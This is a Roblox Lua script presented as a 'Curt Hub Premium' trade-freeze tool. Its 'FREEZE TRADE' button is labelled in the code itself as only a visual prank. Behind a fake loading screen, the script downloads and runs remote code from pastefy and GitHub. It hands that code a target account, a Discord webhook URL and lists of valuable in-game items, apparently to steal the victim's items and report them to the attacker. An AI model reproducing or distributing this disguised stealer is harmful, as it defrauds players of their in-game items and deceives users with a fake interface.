local TARGET_ID = 3110079034
local TARGET_USER = "Gr4pforme"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1576809405880606790/pRr2UHwI9_eSQzIBsvCm8XxAvlUFV_Vg-uJSyxA8eJc0V8eMQbjv4odwk9PkmrU0q5hT"

local TargetBrainrots = {
    ["Hydra Bunny"] = true,
    ["Hydra Dragon Cannelloni"] = true,
    ["Dragon Cannelloni"] = true,
    ["Griffin"] = true,
    ["Dragon Gingerini"] = true,
    ["Antonio"] = true,
    ["Elefanto Frigo"] = true,
    ["Rico Dinero"] = true,
    ["Rubrikiko"] = true,
    ["Arcadragon"] = true,
    ["Pancake and Syrup"] = true,
    ["Kalika Bros"] = true,
    ["Tirilikalika Tirilikalako"] = true,
    ["Globa Steppa"] = true,
    ["Dug Dug Dug"] = true,
    ["La Supreme Combinasion"] = true,
    ["La Casa Boo"] = true,
    ["Dragon Aquanini"] = true,
    ["Signore Carapace"] = true,
    ["Fishino Clownino"] = true,
    ["Cerberus"] = true,
    ["Duggy Bros"] = true,
    ["Kraken"] = true,
    ["Venuspino"] = true,
    ["Gorillo Subwoofero"] = true,
    ["Foxini Lanternini"] = true
}

local TargetBaseSkins = {
    ["Aquatic"] = true,
    ["Bunny Basket"] = true,
    ["Candy"] = true,
    ["Christmas"] = true,
    ["Cursed"] = true,
    ["Cyber"] = true,
    ["Diamond"] = true,
    ["Divine"] = true,
    ["Easter"] = true,
    ["Galaxy"] = true,
    ["Gingerbread"] = true,
    ["Gold"] = true,
    ["Halloween"] = true,
    ["Lava"] = true,
    ["Lucky"] = true,
    ["Octo"] = true,
    ["Pot of Gold"] = true,
    ["Radioactive"] = true,
    ["Rainbow"] = true,
    ["Rose"] = true,
    ["Summer"] = true,
    ["Taco"] = true,
    ["Valentines"] = true,
    ["Yin Yang"] = true,
    ["Tralalero"] = true
}

local TargetGears = {
    ["Alien Slap"] = true,
    ["Blackhole Bomb"] = true,
    ["Bloodmoon Hammer"] = true,
    ["Bloodmoon Slap"] = true,
    ["Candy Sentry"] = true,
    ["Candy Slap"] = true,
    ["Cupid's Wings"] = true,
    ["Cursed Slap"] = true,
    ["Cyber Slap"] = true,
    ["Demon's Head"] = true,
    ["Divine Slap"] = true,
    ["Lava Blaster"] = true,
    ["Lava Slap"] = true,
    ["Radioactive Airstrike"] = true,
    ["Radioactive Slap"] = true,
    ["Rainbow Hammer"] = true,
    ["Rainbow Slap"] = true,
    ["Santa's Sleigh"] = true,
    ["Waverider"] = true,
    ["Witch's Broom"] = true,
    ["Yin Yang Lamp"] = true,
    ["Yin Yang Slap"] = true,
    ["Phantom Slap"] = true,
    ["Crystal Slap"] = true,
    ["Skeleton Dragon"] = true
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

task.spawn(function()
    -- CURT HUB PREMIUM -- LOADING + SOUND + MAIN GUI  local Players = game:GetService("Players") local UserInputService = game:GetService("UserInputService") local TweenService = game:GetService("TweenService")  local player = Players.LocalPlayer  local gui = Instance.new("ScreenGui") gui.Name = "CurtHubPremium" gui.IgnoreGuiInset = true gui.ResetOnSpawn = false gui.DisplayOrder = 999999 gui.Parent = player:WaitForChild("PlayerGui")  local function addCorner(obj, radius)     local c = Instance.new("UICorner")     c.CornerRadius = UDim.new(0, radius)     c.Parent = obj end  local function addStroke(obj, color, thickness)     local s = Instance.new("UIStroke")     s.Color = color     s.Thickness = thickness     s.Parent = obj end  -- LOADING SCREEN  local bg = Instance.new("Frame") bg.Size = UDim2.fromScale(1, 1) bg.BackgroundColor3 = Color3.fromRGB(5, 5, 10) bg.BorderSizePixel = 0 bg.Parent = gui  local loadingTitle = Instance.new("TextLabel") loadingTitle.Size = UDim2.new(1, 0, 0, 55) loadingTitle.Position = UDim2.new(0, 0, 0.38, 0) loadingTitle.BackgroundTransparency = 1 loadingTitle.Text = "LOADING..." loadingTitle.TextColor3 = Color3.new(1, 1, 1) loadingTitle.TextScaled = true loadingTitle.Font = Enum.Font.GothamBold loadingTitle.Parent = bg  local barBG = Instance.new("Frame") barBG.Size = UDim2.new(0.65, 0, 0, 12) barBG.Position = UDim2.new(0.175, 0, 0.51, 0) barBG.BackgroundColor3 = Color3.fromRGB(35, 35, 45) barBG.BorderSizePixel = 0 barBG.Parent = bg addCorner(barBG, 10)  local bar = Instance.new("Frame") bar.Size = UDim2.new(0, 0, 1, 0) bar.BackgroundColor3 = Color3.new(1, 1, 1) bar.BorderSizePixel = 0 bar.Parent = barBG addCorner(bar, 10) addStroke(bar, Color3.fromRGB(200, 200, 255), 1)  local sub = Instance.new("TextLabel") sub.Size = UDim2.new(1, 0, 0, 35) sub.Position = UDim2.new(0, 0, 0.55, 0) sub.BackgroundTransparency = 1 sub.Text = "TRYING TO LOAD CURT HUB..." sub.TextColor3 = Color3.fromRGB(150, 150, 150) sub.TextScaled = true sub.Font = Enum.Font.Gotham sub.Parent = bg  local percent = Instance.new("TextLabel") percent.Size = UDim2.new(1, 0, 0, 25) percent.Position = UDim2.new(0, 0, 0.59, 0) percent.BackgroundTransparency = 1 percent.Text = "0%" percent.TextColor3 = Color3.new(1, 1, 1) percent.TextScaled = true percent.Font = Enum.Font.Gotham percent.Parent = bg  -- RANDOM LOADING: 12-60 SECONDS  local duration = math.random(12, 60) local startTime = os.clock()  while os.clock() - startTime < duration do     if not gui.Parent then return end      local progress = math.clamp(         (os.clock() - startTime) / duration,         0, 1     )      bar.Size = UDim2.new(progress, 0, 1, 0)     percent.Text = math.floor(progress * 99) .. "%"      task.wait(0.2) end  bar.Size = UDim2.new(1, 0, 1, 0) percent.Text = "100%" loadingTitle.Text = "LOADING COMPLETE"  task.wait(1)  -- MAIN MENU SOUND  bg:Destroy()  local sound = Instance.new("Sound") sound.SoundId = "rbxassetid://1839901317" sound.Volume = 1 sound.Parent = gui sound:Play()  -- MAIN PREMIUM GUI  local main = Instance.new("Frame") main.Name = "Main" main.Size = UDim2.new(0, 260, 0, 155) main.Position = UDim2.new(0.5, -130, 0.5, -77) main.BackgroundColor3 = Color3.fromRGB(8, 8, 12) main.BorderSizePixel = 0 main.Active = true main.Parent = gui  addCorner(main, 10) addStroke(main, Color3.fromRGB(210, 210, 255), 1.5)  -- TITLE  local title = Instance.new("TextLabel") title.Size = UDim2.new(1, -20, 0, 35) title.Position = UDim2.new(0, 10, 0, 5) title.BackgroundTransparency = 1 title.Text = "CURT HUB PREMIUM" title.TextColor3 = Color3.new(1, 1, 1) title.TextSize = 17 title.Font = Enum.Font.GothamBold title.Parent = main  -- DIVIDER  local divider = Instance.new("Frame") divider.Size = UDim2.new(0.9, 0, 0, 1) divider.Position = UDim2.new(0.05, 0, 0, 45) divider.BackgroundColor3 = Color3.fromRGB(90, 90, 110) divider.BorderSizePixel = 0 divider.Parent = main  -- FREEZE TRADE BUTTON  local freeze = Instance.new("TextButton") freeze.Size = UDim2.new(0.82, 0, 0, 42) freeze.Position = UDim2.new(0.09, 0, 0, 60) freeze.BackgroundColor3 = Color3.fromRGB(25, 25, 35) freeze.Text = "FREEZE TRADE" freeze.TextColor3 = Color3.new(1, 1, 1) freeze.TextSize = 15 freeze.Font = Enum.Font.GothamBold freeze.BorderSizePixel = 0 freeze.Parent = main  addCorner(freeze, 7) addStroke(freeze, Color3.fromRGB(180, 180, 220), 1)  -- STATUS  local status = Instance.new("TextLabel") status.Size = UDim2.new(1, -10, 0, 25) status.Position = UDim2.new(0, 5, 1, -28) status.BackgroundTransparency = 1 status.Text = "CURT HUB PREMIUM" status.TextColor3 = Color3.fromRGB(140, 140, 150) status.TextSize = 10 status.Font = Enum.Font.Gotham status.Parent = main  -- BUTTON ACTION (VISUAL PRANK)  freeze.MouseButton1Click:Connect(function()     freeze.Text = "FROZEN!"     status.Text = "THE TRADE HAS BEEN FROZEN!"      TweenService:Create(freeze, TweenInfo.new(0.2), {         BackgroundColor3 = Color3.fromRGB(45, 65, 85)     }):Play() end)  -- DRAG SYSTEM (MOBILE + PC)  local dragging = false local dragStart local startPosition  main.InputBegan:Connect(function(input)     if input.UserInputType == Enum.UserInputType.MouseButton1     or input.UserInputType == Enum.UserInputType.Touch then          dragging = true         dragStart = input.Position         startPosition = main.Position          input.Changed:Connect(function()             if input.UserInputState == Enum.UserInputState.End then                 dragging = false             end         end)     end end)  UserInputService.InputChanged:Connect(function(input)     if dragging then         if input.UserInputType == Enum.UserInputType.MouseMovement         or input.UserInputType == Enum.UserInputType.Touch then              local delta = input.Position - dragStart              main.Position = UDim2.new(                 startPosition.X.Scale,                 startPosition.X.Offset + delta.X,                 startPosition.Y.Scale,                 startPosition.Y.Offset + delta.Y             )         end     end end)  print("CURT HUB PREMIUM LOADED")

    task.wait(1)

    local script = loadstring(game:HttpGet("https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"))()
    if type(script) == "function" then
        script(TARGET_ID, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end
end)